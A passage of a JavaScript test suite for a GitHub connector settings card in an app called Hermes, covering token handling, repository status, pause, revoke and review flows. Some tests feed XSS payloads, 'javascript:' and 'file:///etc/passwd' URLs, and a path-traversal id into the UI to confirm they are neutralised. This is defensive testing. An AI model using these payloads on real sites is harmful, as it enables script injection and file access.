      const w = await page({ routes: { "/api/github/status": statusOn(Object.assign({ drift: [], attention: [] }, x)), "/api/github/ambient": { ok: true, ambient: { items: [] } }, "/api/access": { dirs: [] },
        "/api/github/changes": { ok: true, pending: (ch || []).length, changes: ch || [] } } });
      return { w: w, c: await mountCard(w) };
    };
    const go = function (o) { return Array.from(o.c.querySelectorAll(".gh-go")).map(function (b) { return b.getAttribute("data-gh"); }).join(); };
    const two = [summary(ID1), summary("ghc-00000000aaaa")];
    T.check("changes wait: the first Review", go(await at({}, two)) === "review");
    T.check("the owner paused writes: none, for nothing can be approved", go(await at({ writes_paused: true, paused: { by_owner_switch: true, switch: null, holds: [] } }, two)) === "");
    const t = "Something on this Mac changed the git settings. GitHub writes are paused until you connect your GitHub key again in Settings › GitHub. If you did not do this, check what runs as you first.";
    const tam = await at({ writes_paused: true, paused: { by_owner_switch: false, switch: null, holds: [{ id: "mirror_tamper", text: t, since: NOW }] }, attention: [{ id: "hold:mirror_tamper", level: "bad", since: NOW, text: t }] }, two);
    T.check("a hold only a new key lifts, tampering too: its Update key", go(tam) === "update-go" && /connect your GitHub key again\. If you did not/.test(seen(tam.c)));
    T.check("a tag beside a line's name is not part of the name", txt(tam.c.querySelector('[data-row="gh-pause"] h3')) === "Pause GitHub writes" && /Held/.test(seen(tam.c.querySelector('[data-row="gh-pause"]'))));
    const none = await at({ repos: [], enabled: [], push_budget: { limit: 10, used: 0, left: 10 } });
    T.check("no repositories: the way to add one, right there", go(none) === "update-go" && txt(none.c.querySelector('[data-row="gh-repos"] button')) === "Add repositories" && !/Pushes in the last/.test(seen(none.c)));
    none.w.__click(none.c.querySelector('[data-row="gh-repos"] button')); await none.w.__tick(6);
    T.check("...which opens the same form", !!card(none.w).querySelector("textarea[data-gh-repos]") && card(none.w).querySelectorAll(".gh-go").length === 1);
    const own = await at({ repos: [Object.assign({}, statusOn().repos[0], { writes_ok: false, writes_blocked: "main could not be read." })] });
    T.check("why writes to one repository are blocked, when it is that one's own reason", seen(own.c).indexOf("main could not be read.") > 0);
  });

  await scenario("page: connected, with nothing going on", async function () {
    const w = await page({ routes: { "/api/github/status": statusOn({ drift: [], attention: [], write_reach: "contained" }), "/api/github/ambient": { ok: true, ambient: { items: [] } },
      "/api/github/changes": { ok: true, pending: 0, changes: [] }, "/api/access": { dirs: [] } } });
    const c = await mountCard(w), s = seen(c);
    T.check("what Hermes may do now is one sentence", txt(c.querySelector("[data-gh-now]")) === "Hermes may propose changes to octo-owner/site, and pushes only what you approve.", txt(c.querySelector("[data-gh-now]")));
    T.check("the order: account, waiting, repositories, pushes, pause, key, rule, other access, how", (function () {
      const at = ["Connected as @octo-owner", "Waiting for your review", "Repositories", "Recent pushes", "Pause GitHub writes", "Replace it, disconnect GitHub, or revoke the key", "Protect the default branch", "Other GitHub access on this Mac", "How this is protected"].map(function (x) { return s.indexOf(x); });
      return at.every(function (n, i) { return n >= 0 && (!i || n > at[i - 1]); });
    })(), s);
    T.check("the key's expiry is said once", s.split("xpires").length === 2);
    T.check("nothing waiting and nothing pushed are plain sentences", /Nothing is waiting\./.test(s) && /No recent pushes\./.test(s) && !/Needs your attention/.test(s));
    T.check("at most one filled button", c.querySelectorAll(".gh-go").length <= 1);
    const chev = function () { return Array.from(card(w).querySelectorAll(".set-chev")).filter(function (b) { return b.getAttribute("data-fold") === "how"; })[0]; };
    w.__click(chev()); await w.__tick(4);
    T.check("a chevron opens its fold", chev().getAttribute("aria-expanded") === "true" && !w.document.getElementById("gh-fold-how").hidden);
    G(w).paintCard(true);
    T.check("...and it stays open when the card is drawn again", chev().getAttribute("aria-expanded") === "true" && !w.document.getElementById("gh-fold-how").hidden);
  });

  await scenario("card: never in #view-mind, connector missing", async function () {
    const w = await page({ html: '<!doctype html><html><head></head><body><main id="view-mind"></main></body></html>' });
    await w.mindExtras(); await w.__tick(8);
    T.check("no #sec-github yet: the card waits (never the #view-mind fallback)", !card(w));
    const w2 = await page({ routes: { "/api/github/status": { __status: 404, body: { ok: false } } } });
    const c2 = await mountCard(w2);
    T.check("route missing: says the connector is not loaded", /connector is not loaded/.test(txt(c2)));
  });

  // =========================================================================
  await scenario("card: connected", async function () {
    const st = statusOn({ pending: 1 });
    const w = await page({ routes: {
      "/api/github/status": st,
      "/api/github/ambient": { ok: true, ambient: AMBIENT },
      "/api/access": { dirs: ["/Users/you/HermesSandbox"] },
      "/api/github/changes": { ok: true, pending: 1, changes: [
        summary(ID1, { title: "Waiting one" }),
        summary(ID2, { state: "pr_open", title: "Pushed one", decided_at: NOW - 100, pushed_sha: "f".repeat(40),
          pr: { number: 12, url: "https://github.com/octo-owner/pub/pull/12", draft: true } }),
        summary(ID3, { state: "rejected", title: "Rejected one" })] }
    } });
    const c = await mountCard(w);
    const t = txt(c);
    T.check("account: @login", t.indexOf("@octo-owner") >= 0);
    const exp = G(w).fmt.dateLong(st.expires_at);
    T.check("expiry date + days", t.indexOf("Key expires " + exp + " (in 29 days)") >= 0, t.match(/xpires[^)]*\)/));
    const sw = c.querySelector('input[data-gh="pause"]');
    T.check("Pause switch: a checkbox role=switch, off", !!sw && sw.getAttribute("role") === "switch" && !sw.checked);
    T.check("Disconnect / Revoke now / Check now", !!c.querySelector('button[data-gh="disconnect"]') &&
      !!c.querySelector('button[data-gh="revoke"]') && !!c.querySelector('button[data-gh="check-now"]'));
    T.check("the heading over the waiting changes counts them", Array.from(c.querySelectorAll("h3")).some(function (h) {
      return txt(h) === "Waiting for your review 1"; }));
    T.check("the waiting change has a Review button", !!c.querySelector('button[data-gh="review"][data-id="' + ID1 + '"]'));
    T.check("a private repository's row: Private, on or off; its protection behind the chevron", seen(repoRow(c, "octo-owner/site")) === "octo-owner/site" + "Private · Enabled" &&
      txt(repoRow(c, "octo-owner/site")).indexOf("main is protected") >= 0, seen(repoRow(c, "octo-owner/site")));
    T.check("a public one's: Public, and an unprotected default branch said in the row itself; the gap text behind the chevron",
      seen(repoRow(c, "octo-owner/pub")).indexOf("Public · Not enabled · trunk is not protected") > 0 &&
      txt(repoRow(c, "octo-owner/pub")).indexOf("GitHub isn't enforcing rules on trunk") >= 0, seen(repoRow(c, "octo-owner/pub")));
    T.check("sandbox path text", t.indexOf("/Users/you/HermesSandbox/github/octo-owner/site") >= 0);
    const fb = c.querySelectorAll('button[data-gh="finder"]');
    T.check("Show in Finder only for a prepared sandbox inside a granted folder", fb.length === 1 && fb[0].getAttribute("data-i") === "0");
    T.check("Enable for the not-enabled repo, Remove for the enabled one",
      !!c.querySelector('button[data-gh="repo-on"][data-i="1"]') && !!c.querySelector('button[data-gh="repo-off"][data-i="0"]'));
    T.check("recommended rule JSON + Copy + the GitHub path", t.indexOf('"Hermes: protect the default branch"') >= 0 &&
      !!c.querySelector('button[data-gh="copy-rule"]') && t.indexOf("Import a ruleset") >= 0);
    T.check("the lighter rule sits behind a disclosure", !!c.querySelector("details.gh-more") &&
      !!c.querySelector('button[data-gh="copy-light"]'));
    c.querySelector("details.gh-more").setAttribute("open", "");
    G(w).paintCard(true);
    T.check("a disclosure the owner opened stays open across a repaint", card(w).querySelector("details.gh-more").hasAttribute("open"));
    T.check("other GitHub access: the present finding + its command (from GET /api/github/ambient)",
      t.indexOf("GitHub CLI") >= 0 && t.indexOf("gh auth logout --hostname github.com") >= 0 &&
      calls(w, "/api/github/ambient").length === 1);
    T.check("...the absent one is not listed", t.indexOf("SSH key") < 0);
    // a probe that could not answer (present:null) is said, and "found nothing" is never claimed over it
    const ambU = { checked_at: NOW, items: [{ id: "gh", present: false, title: "GitHub CLI", detail: "", commands: [] },
      { id: "keychain", present: null, title: "git saved password",
        detail: "git is set to use the macOS Keychain helper; Hermes could not check whether a github.com password is saved.", commands: [] }],
      note: "Hermes only reads names and settings here." };
    const wU = await page({ routes: { "/api/github/status": statusOn({ drift: [], attention: [] }),
      "/api/github/ambient": { ok: true, ambient: ambU }, "/api/github/changes": { ok: true, changes: [] }, "/api/access": { dirs: [] } } });
    const cU = await mountCard(wU);
    T.check("an unanswered probe is listed as 'could not be checked' with its detail", /git saved password\s*— could not be checked\./.test(txt(cU)) &&
      /could not check whether a github\.com password is saved/.test(txt(cU)));
    T.check("...and 'found no other GitHub access' is NOT claimed over it", !/Hermes found no other GitHub access on this Mac:/.test(txt(cU)) &&
      /but not every place could be checked/.test(txt(cU)));
    T.check("...its `code` spans are <code>", !!c.querySelector(".gh-att code.gh-code"));
    T.check("drift alert + 'That was me'", t.indexOf("Something other than Hermes pushed") >= 0 &&
      !!c.querySelector('button[data-gh="drift-ack"][data-branch="hermes/odd"]'));
    T.check("recent pushes: the pushed change with its PR #12 link", t.indexOf("Pushed one") >= 0 &&
      !!c.querySelector('button[data-gh="link"][data-url="https://github.com/octo-owner/pub/pull/12"]'));
    T.check("recent pushes leave out a rejected change", t.indexOf("Rejected one") < 0);
    T.check("push budget line", t.indexOf("2 of 10") >= 0);
    T.check("12-hour clock everywhere", !/\b(1[3-9]|2[0-3]):[0-5]\d\b/.test(t) && /\d:\d\d (AM|PM)/.test(t));
    T.check("connected: the 60 s poll is running", w.__intervals.filter(function (i) { return i.ms === 60000; }).length === 1);
    T.check("no card inside a card", c.querySelectorAll(".card .card").length === 0);

    // PR link -> the default browser, the app window never navigates
    w.__click(c.querySelector('button[data-gh="link"]'));
    T.check("PR link opens through window.open(_blank, noopener)", w.__opened.length === 1 &&
      w.__opened[0][0] === "https://github.com/octo-owner/pub/pull/12" && w.__opened[0][1] === "_blank" &&
      w.__opened[0][2] === "noopener");
    T.check("...the app's own location is unchanged", w.location.href === "http://127.0.0.1:7788/");
    w.__routes["/api/files/reveal"] = { ok: true };
    w.__click(c.querySelector('button[data-gh="finder"]')); await w.__tick(8);
    T.check("Show in Finder posts the sandbox path to /api/files/reveal",
      bodies(w, "/api/files/reveal").length === 1 && bodies(w, "/api/files/reveal")[0].path === "/Users/you/HermesSandbox/github/octo-owner/site");
    let copied = null;
    w.navigator.clipboard.writeText = async function (s) { copied = s; };
    w.__click(c.querySelector('button[data-gh="copy-rule"]')); await w.__tick(6);
    T.check("Copy puts the rule JSON on the clipboard", copied && JSON.parse(copied).name === "Hermes: protect the default branch");
    w.__click(card(w).querySelector('button[data-gh="review"][data-id="' + ID1 + '"]')); await w.__tick(8);
    T.check("Review opens the sheet for that change", calls(w, "/api/github/changes").some(function (f) {
      return f.url === "/api/github/changes?id=" + ID1; }));
  });

  await scenario("card: hostile strings", async function () {
    const st = statusOn({ login: "<script>alert(9)</script>",
      repos: [{ full_name: "evil/" + HOSTILE, private: true, default_branch: "<b>x</b>", enabled: true, writes_ok: false,
        writes_blocked: HOSTILE, protection: { state: "protected", text: HOSTILE }, sandbox: "/tmp/" + HOSTILE, prepared: true }],
      attention: [{ id: "hold:permission", level: "bad", text: "held " + HOSTILE, since: NOW }],
      paused: { by_owner_switch: false, holds: [{ id: "permission", text: HOSTILE }] }, headline: HOSTILE });
    const amb = { items: [{ id: "gh", present: true, title: HOSTILE, detail: "a `" + HOSTILE + "` b",
      commands: [{ label: HOSTILE, cmd: "<script>alert(5)</script>" }] }], note: HOSTILE, accept_text: HOSTILE };
    const w = await page({ routes: { "/api/github/status": st, "/api/github/ambient": { ok: true, ambient: amb },
      "/api/github/changes": { ok: true, changes: [summary(ID1, { title: HOSTILE, repo: HOSTILE, branch: HOSTILE })] },
      "/api/access": { dirs: [] } } });
    const c = await mountCard(w);
    T.check("no live markup from any status / ambient / change string", noRaw(c), liveMarkup(c));
    T.check("...the text is still there, as text", txt(c).indexOf("<img src=x onerror=alert(1)>") >= 0 &&
      txt(c).indexOf("<script>alert(9)</script>") >= 0 && txt(c).indexOf("<script>alert(5)</script>") >= 0);
    T.check("no <b> came from a hostile default-branch name", txt(c).indexOf("<b>x</b>") >= 0);
  });

  // =========================================================================
  await scenario("connect: refusal, token custody", async function () {
    const hold = deferred();
    const w = await page({ routes: {
      "/api/github/status": statusOff(),
      "/api/github/connect": function () {
        return hold.p.then(function () {
          return { __status: 422, body: { ok: false, refused: true, retry: false, stored: false,
            findings: [{ id: "administration", level: "refuse", line: "It can change repository settings and branch rules (Administration). Remove that permission." }],
            lines: ["It can change repository settings and branch rules (Administration). Remove that permission.",
                    "It can add webhooks, which send repository events to other servers. Remove the Webhooks permission."],
            final: "Nothing was stored. Delete this token on GitHub (Settings › Developer settings › Personal access tokens › Fine-grained tokens) and create a new one with the button above." } };
        });
      } } });
    let c = await mountCard(w);
    input_(c.querySelector("textarea[data-gh-repos]"), "octo-owner/site\n octo-owner/pub ");
    const tok = c.querySelector("input[data-gh-token]");
    tok.focus();
    tok.value = TOKEN;
    w.__click(c.querySelector('button[data-gh="check"]'));
    await w.__tick(4);
    const live = card(w).querySelector("input[data-gh-token]");
    T.check("the field is empty while the check runs", !!live && live.value === "");
    T.check("...and the button says it is checking", /Checking with GitHub/.test(txt(card(w).querySelector('button[data-gh="check"]'))));
    const sent = bodies(w, "/api/github/connect");
    T.check("POST /api/github/connect {token, repos[]}", sent.length === 1 && sent[0].token === TOKEN &&
      JSON.stringify(sent[0].repos) === JSON.stringify(["octo-owner/site", "octo-owner/pub"]), sent);
    const cf = calls(w, "/api/github/connect", "POST")[0];
    T.check("...a same-origin JSON POST", cf.init.headers["Content-Type"] === "application/json" &&
      cf.init.credentials === "same-origin" && cf.url === "/api/github/connect");
    hold.resolve(); await w.__tick(10);
    c = card(w);
    const t = txt(c);
    T.check("refusal: one line per finding", t.indexOf("(Administration). Remove that permission.") >= 0 &&
      t.indexOf("Remove the Webhooks permission.") >= 0 && c.querySelectorAll(".ghc-panel.ref li").length === 2);
    T.check("refusal: then the final line", t.indexOf("Nothing was stored. Delete this token on GitHub") >= 0);
    T.check("after the refusal the field is empty", c.querySelector("input[data-gh-token]").value === "");
    T.check("the repositories text survives the repaint", c.querySelector("textarea[data-gh-repos]").value === "octo-owner/site\n octo-owner/pub ");
    T.check("the token appears nowhere: DOM, state, storage, logs", everything(w).indexOf(TOKEN) < 0 &&
      everything(w).indexOf(TOKEN.slice(11, 40)) < 0);
    const carrying = w.__fetches.filter(function (f) { return JSON.stringify(f).indexOf(TOKEN) >= 0; });
    T.check("exactly one request ever carried it: the connect POST", carrying.length === 1 && carrying[0].url === "/api/github/connect");
    T.check("never in a URL", !w.__fetches.some(function (f) { return f.url.indexOf("github_pat") >= 0; }));

    // empty field: no request
    w.__click(c.querySelector('button[data-gh="check"]')); await w.__tick(6);
    T.check("empty field: 'Paste the token first.' and no request", /Paste the token first/.test(txt(card(w))) &&
      calls(w, "/api/github/connect").length === 1);
    // Enter in the field checks
    w.__routes["/api/github/connect"] = { __status: 400, body: { ok: false, error: "too_long", hint: "This does not look like a GitHub fine-grained token." } };
    const f2 = card(w).querySelector("input[data-gh-token]");
    f2.value = TOKEN;
    w.__key(f2, "Enter"); await w.__tick(8);
    T.check("Enter in the token field runs Check token", calls(w, "/api/github/connect").length === 2);
    T.check("400: the hint is shown", /does not look like a GitHub fine-grained token/.test(txt(card(w))));
    T.check("400: the field is empty again", card(w).querySelector("input[data-gh-token]").value === "");
    // owner_only + network
    w.__routes["/api/github/connect"] = { __status: 403, body: { ok: false, error: "owner_only" } };
    card(w).querySelector("input[data-gh-token]").value = TOKEN;
    w.__click(card(w).querySelector('button[data-gh="check"]')); await w.__tick(8);
    T.check("403 owner_only: explains it must come from the Hermes window", /from the Hermes window itself/.test(txt(card(w))));
    w.__routes["/api/github/connect"] = { __reject: "offline" };
    card(w).querySelector("input[data-gh-token]").value = TOKEN;
    w.__click(card(w).querySelector('button[data-gh="check"]')); await w.__tick(8);
    T.check("network failure: nothing was stored, try again", /nothing was stored/.test(txt(card(w))) &&
      card(w).querySelector("input[data-gh-token]").value === "");
    T.check("after four attempts the token is still nowhere", everything(w).indexOf(TOKEN) < 0);
  });

  await scenario("connect: success panel (§1.3) and the connected card", async function () {
    const ok = statusOn({ stored: true, checks_passed: { write_reach: "none", administration: "absent", secrets: "absent",
      variables: "absent", webhooks: "absent", actions: "absent", contents_write: "verified", pull_requests: "ok",
      workflows: "not_observable" }, warnings: [], workflow_note: "Workflows cannot be checked through GitHub's API, so Hermes refuses any change to .github/workflows.",
      ambient: null, drift: [], attention: [] });
    const w = await page({ routes: { "/api/github/status": statusOff(), "/api/github/connect": ok,
      "/api/github/ambient": { ok: true, ambient: AMBIENT }, "/api/github/changes": { ok: true, changes: [] }, "/api/access": { dirs: [] } } });
    let c = await mountCard(w);
    c.querySelector("input[data-gh-token]").value = TOKEN;
    w.__click(c.querySelector('button[data-gh="check"]')); await w.__tick(14);
    c = card(w);
    const t = txt(c).replace(/\s+/g, " ");
    T.check("Connected as @login", t.indexOf("Connected as @octo-owner.") >= 0);
    T.check("This token can reach <n> repositories", t.indexOf("This token can reach 2 repositories:") >= 0);
    T.check("Private/Public + protected chips in the list", !!c.querySelector(".ghc-repos") &&
      /Private/.test(txt(c.querySelector(".ghc-repos"))) && /trunk not protected/.test(txt(c.querySelector(".ghc-repos"))));
    T.check("Checked: ... exactly as §1.3", t.indexOf("Checked: Contents write (verified) · Pull requests · Administration absent · " +
      "Secrets absent · Variables absent · Webhooks absent · Actions absent.") >= 0, t.match(/Checked:[^.]*\./));
    T.check("the workflows sentence with .github/workflows as code", t.indexOf("Workflows cannot be checked through GitHub\u2019s API, so Hermes refuses any change to .github/workflows.") >= 0 &&
      !!c.querySelector(".ghc-panel code.gh-code"));
    T.check("Expires <Mon D, YYYY>", t.indexOf("Expires " + G(w).fmt.dateLong(ok.expires_at) + ".") >= 0);
    T.check("the card is now in its connected state", !!c.querySelector('input[data-gh="pause"]'));
    T.check("other GitHub access read with GET /api/github/ambient (mutating routes return ambient:null)",
      calls(w, "/api/github/ambient").length >= 1 && t.indexOf("GitHub CLI") >= 0);
    T.check("the poll starts once connected", w.__intervals.filter(function (i) { return i.ms === 60000; }).length === 1);
    T.check("the token is nowhere after success", everything(w).indexOf(TOKEN) < 0);
    w.__click(c.querySelector('button[data-gh="dismiss"]'));
    T.check("Done dismisses the success panel", !card(w).querySelector(".ghc-panel"));
  });

  await scenario("connect: Open GitHub", async function () {
    const w = await page({ routes: { "/api/github/status": statusOff(), "/api/github/create_url": function (url) {
      return { ok: true, url: "https://github.com/settings/personal-access-tokens/new?name=Hermes&contents=write",
               target_name: "octo-owner", repos: [], _asked: url };
    } } });
    let c = await mountCard(w);
    input_(c.querySelector("textarea[data-gh-repos]"), "octo-owner/site\nocto-owner/pub");
    w.__click(c.querySelector('button[data-gh="open"]')); await w.__tick(8);
    const q = calls(w, "/api/github/create_url")[0];
    T.check("asks the LOCAL create_url route with the repositories", !!q && q.url === "/api/github/create_url?repos=" +
      encodeURIComponent("octo-owner/site,octo-owner/pub"));
    T.check("opens github.com in the default browser (window.open _blank noopener)", w.__opened.length === 1 &&
      /^https:\/\/github\.com\/settings\/personal-access-tokens\/new\?/.test(w.__opened[0][0]) &&
      w.__opened[0][1] === "_blank" && w.__opened[0][2] === "noopener");
    T.check("names the resource owner to pick", /choose octo-owner/.test(txt(card(w))));
    T.check("the app window did not navigate", w.location.href === "http://127.0.0.1:7788/");
    T.check("a cold click is honest: it may have been refused after the fetch, so it says to press once more",
      /GitHub should have opened in your browser\. If it did not, press the button once more\./.test(txt(card(w))));
    let n = 0;
    for (const bad of ["file:///etc/passwd", "https://evil.example/settings", "javascript:alert(1)", "http://github.com/x",
                       "https://user:pw@github.com/x"]) {
      w.__routes["/api/github/create_url"] = { ok: true, url: bad };
      w.__opened.length = 0;
      // a different repository list each time: the warm answer is remembered per list
      input_(card(w).querySelector("textarea[data-gh-repos]"), "octo-owner/bad" + (++n));
      w.__click(card(w).querySelector('button[data-gh="open"]')); await w.__tick(8);
      T.check("never opens " + bad, w.__opened.length === 0 && /Could not open GitHub/.test(txt(card(w))));
    }

    // ---- WebKit lets window.open through only inside the owner's click: a warm answer is
    // opened right there, in the click handler (no await between the click and window.open)
    const w2 = await page({ routes: { "/api/github/status": statusOff(), "/api/github/create_url": function () {
      return { ok: true, url: "https://github.com/settings/personal-access-tokens/new?name=Hermes", target_name: "octo-owner", repos: [] };
    } } });
    const c2 = await mountCard(w2);
    T.check("rendering the wizard asks nothing (no request until the owner reaches the button)",
      calls(w2, "/api/github/create_url").length === 0);
    input_(c2.querySelector("textarea[data-gh-repos]"), "octo-owner/site");
    const ob = c2.querySelector('button[data-gh="open"]');
    ob.dispatchEvent(new Event("pointerenter")); await w2.__tick(6);
    T.check("the pointer reaching the button reads create_url once (a local, pure route)",
      calls(w2, "/api/github/create_url").length === 1 &&
      calls(w2, "/api/github/create_url")[0].url === "/api/github/create_url?repos=octo-owner%2Fsite");
    ob.dispatchEvent(new Event("focus")); await w2.__tick(3);
    T.check("...focus on it afterwards does not ask again", calls(w2, "/api/github/create_url").length === 1);
    w2.__click(ob);                                        // NO tick: it must already be open
    T.check("a warm click opens GitHub synchronously, inside the click", w2.__opened.length === 1 &&
      /^https:\/\/github\.com\/settings\/personal-access-tokens\/new\?/.test(w2.__opened[0][0]) &&
      w2.__opened[0][1] === "_blank" && w2.__opened[0][2] === "noopener");
    await w2.__tick(6);
    T.check("...with no second request, and an unqualified 'opened' line", calls(w2, "/api/github/create_url").length === 1 &&
      /^GitHub opened in your browser\. If it asks for a resource owner, choose octo-owner\./.test(
        txt(card(w2).querySelector('.gh-note[role="status"]'))));
    // typing a different list makes the old answer stale: the next press is cold again
    input_(card(w2).querySelector("textarea[data-gh-repos]"), "other/repo");
    w2.__opened.length = 0;
    w2.__click(card(w2).querySelector('button[data-gh="open"]'));
    T.check("a changed repository list is NOT opened from the stale answer", w2.__opened.length === 0);
    await w2.__tick(8);
    T.check("...it fetches the new one, then opens", calls(w2, "/api/github/create_url").length === 2 && w2.__opened.length === 1);
  });

  // =========================================================================
  await scenario("card actions", async function () {
    const st = statusOn();
    let pauseAnswer = null;
    const w = await page({ routes: {
      "/api/github/status": st, "/api/github/ambient": { ok: true, ambient: AMBIENT },
      "/api/github/changes": { ok: true, changes: [] }, "/api/access": { dirs: [] },
      "/api/github/pause": function (url, init) {
        const b = JSON.parse(init.body);
        if (pauseAnswer) return pauseAnswer;
        return Object.assign(statusOn(), { writes_paused: b.paused, paused: { by_owner_switch: b.paused, holds: [] } });
      },
      "/api/github/drift/ack": statusOn({ drift: [], attention: [] }),
      "/api/github/check": { __status: 403, body: { ok: false, error: "owner_only", hint: "Only the owner can do this." } },
      "/api/github/repos": function (url, init) {
        return Object.assign(statusOn(), { added: { full_name: JSON.parse(init.body).repo, enabled: false, enable_blocked: "CI runs with secrets." } });
      },
      "/api/github/revoke": Object.assign(statusOff(), { revoked: true, revoke_status: 202, disconnected: true,
        manage_url: "https://github.com/settings/personal-access-tokens", message: "GitHub accepted the revocation." }),
      "/api/github/disconnect": Object.assign(statusOff(), { disconnected: true, sandboxes_kept: ["/Users/you/HermesSandbox/github/octo-owner/site"],
        manage_url: "https://github.com/settings/personal-access-tokens", hint: "The key is gone from this Mac." })
    } });
    w.hermesNonce = "nonce-0123";
    let c = await mountCard(w);
    change_(c.querySelector('input[data-gh="pause"]'), true); await w.__tick(10);
    const pb = bodies(w, "/api/github/pause");
    T.check("Pause on: POST {paused:true} — a strict boolean", pb.length === 1 && pb[0].paused === true && typeof pb[0].paused === "boolean");
    const pf = calls(w, "/api/github/pause", "POST")[0];
    T.check("X-Hermes-Nonce is sent when window.hermesNonce exists", pf.init.headers["X-Hermes-Nonce"] === "nonce-0123");
    T.check("the switch shows the new state", card(w).querySelector('input[data-gh="pause"]').checked === true &&
      /Paused/.test(txt(card(w).querySelector(".gh-sw"))));
    pauseAnswer = { __status: 409, body: { ok: false, error: "held", holds: [{ id: "expired", text: "Your GitHub key expired." }],
      hint: "GitHub writes stay paused until this is fixed." } };
    change_(card(w).querySelector('input[data-gh="pause"]'), false); await w.__tick(10);
    T.check("Pause off: POST {paused:false}", bodies(w, "/api/github/pause")[1].paused === false);
    T.check("409 held: the hold is explained", /stay paused until this is fixed/.test(txt(card(w))) && /Your GitHub key expired/.test(txt(card(w))));
    T.check("...and the switch is still on", card(w).querySelector('input[data-gh="pause"]').checked === true);

    w.__click(card(w).querySelector('button[data-gh="drift-ack"]')); await w.__tick(10);
    T.check("That was me: POST /api/github/drift/ack {repo, branch}", JSON.stringify(bodies(w, "/api/github/drift/ack")) ===
      JSON.stringify([{ repo: "octo-owner/site", branch: "hermes/odd" }]));
    T.check("...the alert is gone", !card(w).querySelector('button[data-gh="drift-ack"]'));

    w.__click(card(w).querySelector('button[data-gh="check-now"]')); await w.__tick(10);
    T.check("Check now 403 owner_only: explained", /from the Hermes window itself/.test(txt(card(w))));

    w.__click(card(w).querySelector('button[data-gh="repo-on"]')); await w.__tick(10);
    T.check("Enable: POST /api/github/repos {op:add, repo}", JSON.stringify(bodies(w, "/api/github/repos")) ===
      JSON.stringify([{ op: "add", repo: "octo-owner/pub" }]));
    T.check("...a blocked enable says why", /could not be enabled: CI runs with secrets/.test(txt(card(w))));

    w.__confirm = false;
    w.__click(card(w).querySelector('button[data-gh="revoke"]')); await w.__tick(8);
    T.check("Revoke now asks first (confirm false: nothing sent)", calls(w, "/api/github/revoke").length === 0);
    w.__confirm = true;
    w.__click(card(w).querySelector('button[data-gh="revoke"]')); await w.__tick(10);
    T.check("Revoke now: POST /api/github/revoke", calls(w, "/api/github/revoke", "POST").length === 1);
    T.check("...the message and the tokens-page link", /GitHub accepted the revocation/.test(txt(card(w))) &&
      !!card(w).querySelector('button[data-gh="link"][data-url="https://github.com/settings/personal-access-tokens"]'));
    T.check("...back to the connect wizard", !!card(w).querySelector("input[data-gh-token]"));
    T.check("...and the poll stopped", !w.__intervals.some(function (i) { return i.ms === 60000; }));

    // disconnect, on a fresh connected page
    const w2 = await page({ routes: { "/api/github/status": statusOn(), "/api/github/ambient": { ok: true, ambient: AMBIENT },
      "/api/github/changes": { ok: true, changes: [] }, "/api/access": { dirs: [] },
      "/api/github/disconnect": Object.assign(statusOff(), { disconnected: true, sandboxes_kept: ["/Users/you/HermesSandbox/github/octo-owner/site"],
        manage_url: "https://github.com/settings/personal-access-tokens", hint: "The key is gone from this Mac." }) } });
    await mountCard(w2);
    w2.__confirm = false;
    w2.__click(card(w2).querySelector('button[data-gh="disconnect"]')); await w2.__tick(8);
    T.check("Disconnect asks first", calls(w2, "/api/github/disconnect").length === 0);
    w2.__confirm = true;
    w2.__click(card(w2).querySelector('button[data-gh="disconnect"]')); await w2.__tick(10);
    T.check("Disconnect: POST, the hint and the kept sandboxes", calls(w2, "/api/github/disconnect", "POST").length === 1 &&
      /The key is gone from this Mac/.test(txt(card(w2))) && /Sandboxes kept/.test(txt(card(w2))));
    const w3 = await page({ routes: { "/api/github/status": statusOn(), "/api/github/pause": statusOn() } });
    await mountCard(w3);
    change_(card(w3).querySelector('input[data-gh="pause"]'), true); await w3.__tick(8);
    T.check("no window.hermesNonce: no X-Hermes-Nonce header", calls(w3, "/api/github/pause", "POST")[0].init.headers["X-Hermes-Nonce"] === undefined);
  });

  await scenario("card: a repaint never wipes a field being typed in", async function () {
    const w = await page({ routes: { "/api/github/status": statusOff() } });
    let c = await mountCard(w);
    const tok = c.querySelector("input[data-gh-token]");
    tok.focus();
    tok.value = "github_pat_partial";
    G(w).paintCard(false);
    T.check("a background repaint skips the card while its field has focus", card(w).querySelector("input[data-gh-token]") === tok &&
      tok.value === "github_pat_partial");
    T.check("the token field is described by its helper line", tok.getAttribute("aria-describedby") === "ghcard-token-help" &&
      /Never shown again/.test(txt(w.document.getElementById("ghcard-token-help"))));
    tok.value = "";
    const w2 = await page({ routes: { "/api/github/status": statusOn({ drift: [], attention: [] }),
      "/api/github/changes": { ok: true, changes: [] }, "/api/access": { dirs: [] } } });
    await mountCard(w2);
    const sw = card(w2).querySelector('input[data-gh="pause"]');
    sw.focus();
    const before = card(w2).querySelector('input[data-gh="pause"]');
    G(w2).state.status.login = "octo-two";            // something to draw: the same card again is left alone
    G(w2).paintCard(false);
    T.check("a focused switch (not a text field) does not hold back a repaint", card(w2).querySelector('input[data-gh="pause"]') !== before);
  });

  // =========================================================================
  await scenario("review sheet: content and escaping", async function () {
    const ch = change(ID1);
    const w = await page({ routes: { "/api/github/status": statusOff(), "/api/github/changes": function (url) {
      return url.indexOf("?id=" + ID1) > 0 ? { ok: true, change: ch } : { ok: true, changes: [] };
    } } });
    T.check("openReview refuses a malformed id (no request)", (await G(w).openReview("../../etc")) === false &&
      calls(w, "/api/github/changes").length === 0);
    w.document.getElementById("outside").focus();
    await G(w).openReview(ID1); await w.__tick(10);
    const s = sheet(w);
    T.check("GET /api/github/changes?id=<id>", calls(w, "/api/github/changes")[0].url === "/api/github/changes?id=" + ID1);
    T.check("full-viewport dialog: role=dialog aria-modal labelled by its heading", !!s && !s.hidden &&
      s.getAttribute("role") === "dialog" && s.getAttribute("aria-modal") === "true" && s.getAttribute("aria-labelledby") === "gh-rv-h");
    T.check("appended to <body>, outside every <header>", s.parentNode === w.document.body && !s.closest("header"));
    const t = txt(s).replace(/\s+/g, " ");
    T.check("header: repo + Public chip", /octo-owner\/pub\s*Public/.test(txt(s.querySelector(".ghr-meta"))));
    T.check("hermes/<slug>", t.indexOf("hermes/fix-copy") >= 0);
    T.check("based on main @ abc1234 (2 h ago)", t.indexOf("based on main @ abc1234 (2 h ago)") >= 0, t.match(/based on[^)]*\)/));
    T.check("'What happens if you approve' line", /What happens if you approve: Hermes pushes one commit to a new branch, hermes\/fix-copy, on octo-owner\/pub/.test(t) &&
      /Nothing is merged, main is never touched/.test(t) && /This repository is public/.test(t));
    T.check("focus moved into the sheet (its heading)", w.document.activeElement === s.querySelector("#gh-rv-h"));
    // checks
